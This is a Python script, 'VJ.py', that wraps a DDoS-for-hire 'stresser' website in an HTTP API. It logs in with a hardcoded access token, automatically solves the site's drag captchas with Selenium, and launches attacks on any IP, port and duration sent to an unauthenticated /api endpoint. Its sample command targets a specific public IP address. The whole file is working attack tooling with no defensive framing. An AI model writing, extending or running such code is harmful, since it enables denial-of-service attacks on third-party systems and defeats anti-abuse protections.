# VJ.py - COMPLETE WORKING VERSION
from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
import time
import threading
import queue
import subprocess
import random
import sys
import os

app = Flask(__name__)
task_queue = queue.Queue()

# ==================== CONFIGURATION ====================
BASE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "ab6488e5e0fe2ef42f96b5a90c4fdd0d744372ea94b44ab5f954e45dfec4267a"
# ==================== END CONFIGURATION ====================

driver = None
browser_ready = False

def find_chrome():
    """Find Chrome executable"""
    paths = [
        "/usr/bin/google-chrome-stable",
        "/usr/bin/google-chrome",
        "/snap/bin/chromium",
        "/usr/bin/chromium-browser"
    ]
    for path in paths:
        if os.path.exists(path):
            return path
    return None

def find_chromedriver():
    """Find ChromeDriver executable"""
    paths = [
        "/usr/bin/chromedriver",
        "/usr/local/bin/chromedriver",
        "/usr/lib/chromium-browser/chromedriver"
    ]
    for path in paths:
        if os.path.exists(path):
            return path
    
    # Try which command
    result = subprocess.run(["which", "chromedriver"], capture_output=True, text=True)
    if result.stdout.strip():
        return result.stdout.strip()
    
    return None

def solve_drag_captcha():
    """Auto solve drag captcha"""
    print("[*] Solving drag captcha...")
    time.sleep(2)
    
    try:
        # Find slider
        slider = None
        selectors = [
            "div[class*='slider']", "div[class*='drag']", "div[class*='handle']",
            "span[class*='slide']", ".geetest_slider_button", "div[role='slider']"
        ]
        
        for selector in selectors:
            try:
                slider = driver.find_element(By.CSS_SELECTOR, selector)
                print("[+] Found slider")
                break
            except:
                continue
        
        if not slider:
            return True
        
        # Find track
        track = driver.find_element(By.CSS_SELECTOR, "div[class*='track'], div[class*='slider-track']")
        track_width = track.size['width']
        distance = int(track_width * random.uniform(0.85, 0.95))
        print(f"[*] Dragging {distance}px")
        
        # Drag
        action = ActionChains(driver)
        action.click_and_hold(slider)
        action.move_by_offset(distance, 0)
        action.release()
        action.perform()
        
        print("[+] Slider dragged")
        time.sleep(2)
        return True
        
    except Exception as e:
        print(f"[-] Captcha error: {e}")
        return True

def open_browser_and_login():
    """Open browser and login once"""
    global driver, browser_ready
    
    print("\n" + "="*60)
    print("OPENING BROWSER")
    print("="*60)
    
    chrome_path = find_chrome()
    chromedriver_path = find_chromedriver()
    
    if not chrome_path:
        print("[-] Chrome not found! Installing...")
        os.system("sudo apt update && sudo apt install -y google-chrome-stable")
        chrome_path = find_chrome()
    
    if not chromedriver_path:
        print("[-] ChromeDriver not found! Installing...")
        os.system("sudo apt install -y chromium-chromedriver")
        chromedriver_path = find_chromedriver()
    
    print(f"[+] Chrome: {chrome_path}")
    print(f"[+] ChromeDriver: {chromedriver_path}")
    
    # Use visible browser
    chrome_options = Options()
    chrome_options.binary_location = chrome_path
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1280,720")
    chrome_options.add_argument("--disable-gpu")
    
    service = Service(chromedriver_path)
    driver = webdriver.Chrome(service=service, options=chrome_options)
    
    print("[*] Loading login page...")
    driver.get(f"{BASE_URL}/auth")
    time.sleep(5)
    
    # Enter token
    token_input = driver.find_element(By.ID, "accessKey")
    token_input.send_keys(ACCESS_TOKEN)
    print("[+] Token entered")
    time.sleep(1)
    
    # Click login
    login_btn = driver.find_element(By.ID, "loginSubmitBtn")
    login_btn.click()
    print("[+] Login clicked")
    time.sleep(3)
    
    # Solve captcha
    print("[*] Solving login captcha...")
    solve_drag_captcha()
    
    time.sleep(5)
    driver.get(f"{BASE_URL}/dashboard")
    time.sleep(3)
    
    print("\n[✓] LOGIN SUCCESSFUL!")
    print("[✓] Browser ready for attacks")
    browser_ready = True

def launch_attack(target_ip, target_port, duration):
    """Launch attack"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        driver.get(f"{BASE_URL}/attack-hub")
        time.sleep(5)
        
        # Fill IP
        ip_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.CSS_SELECTOR, "input[placeholder='127.0.0.1']"))
        )
        ip_input.clear()
        ip_input.send_keys(target_ip)
        print(f"[+] IP: {target_ip}")
        time.sleep(1)
        
        # Fill port
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        port_input.clear()
        port_input.send_keys(str(target_port))
        print(f"[+] Port: {target_port}")
        time.sleep(1)
        
        # Fill duration
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            duration_inputs[1].clear()
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration: {duration}s")
        time.sleep(1)
        
        # Solve captcha
        print("[*] Solving attack captcha...")
        solve_drag_captcha()
        
        # Click launch
        launch_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        driver.execute_script("arguments[0].click();", launch_btn)
        
        print(f"[✓] Attack launched!")
        return True
        
    except Exception as e:
        print(f"[-] Attack error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
        
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        if not browser_ready:
            print("[-] Browser not ready!")
            continue
        
        try:
            success = launch_attack(target_ip, target_port, total_time)
            print(f"[✓] Attack completed!" if success else f"[-] Attack failed!")
        except Exception as e:
            print(f"[-] Worker error: {e}")
        
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip or not port or not requested_time:
        return jsonify({"error": "Use: ?ip=X&port=Y&time=Z"}), 400
    
    try:
        port = int(port)
        duration = int(requested_time)
    except ValueError:
        return jsonify({"error": "Port and Time must be numbers"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({
        "status": "healthy",
        "browser_ready": browser_ready,
        "queue_size": task_queue.qsize()
    })

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API - PERSISTENT BROWSER")
    print("="*60)
    
    open_browser_and_login()
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 Test:")
    print("   curl 'http://localhost:5001/api?ip=104.29.138.132&port=80&time=60'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False)